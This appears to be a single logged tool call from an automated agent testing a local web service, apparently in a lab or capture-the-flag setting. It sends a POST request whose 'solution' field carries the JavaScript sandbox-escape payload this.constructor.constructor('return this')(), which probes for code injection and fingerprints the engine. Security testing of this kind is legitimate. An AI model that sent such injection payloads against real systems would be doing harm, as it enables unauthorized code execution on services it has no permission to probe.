# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 检查响应是否偏离TypeError基线或泄露引擎特征","directly_call_identifier":"probe_js_engine_via_constructor","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"solution=this.constructor.constructor('return this')()","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32817/page"},"next_movements":[{"id":"probe_js_engine_type","op":"doing"}]}
```

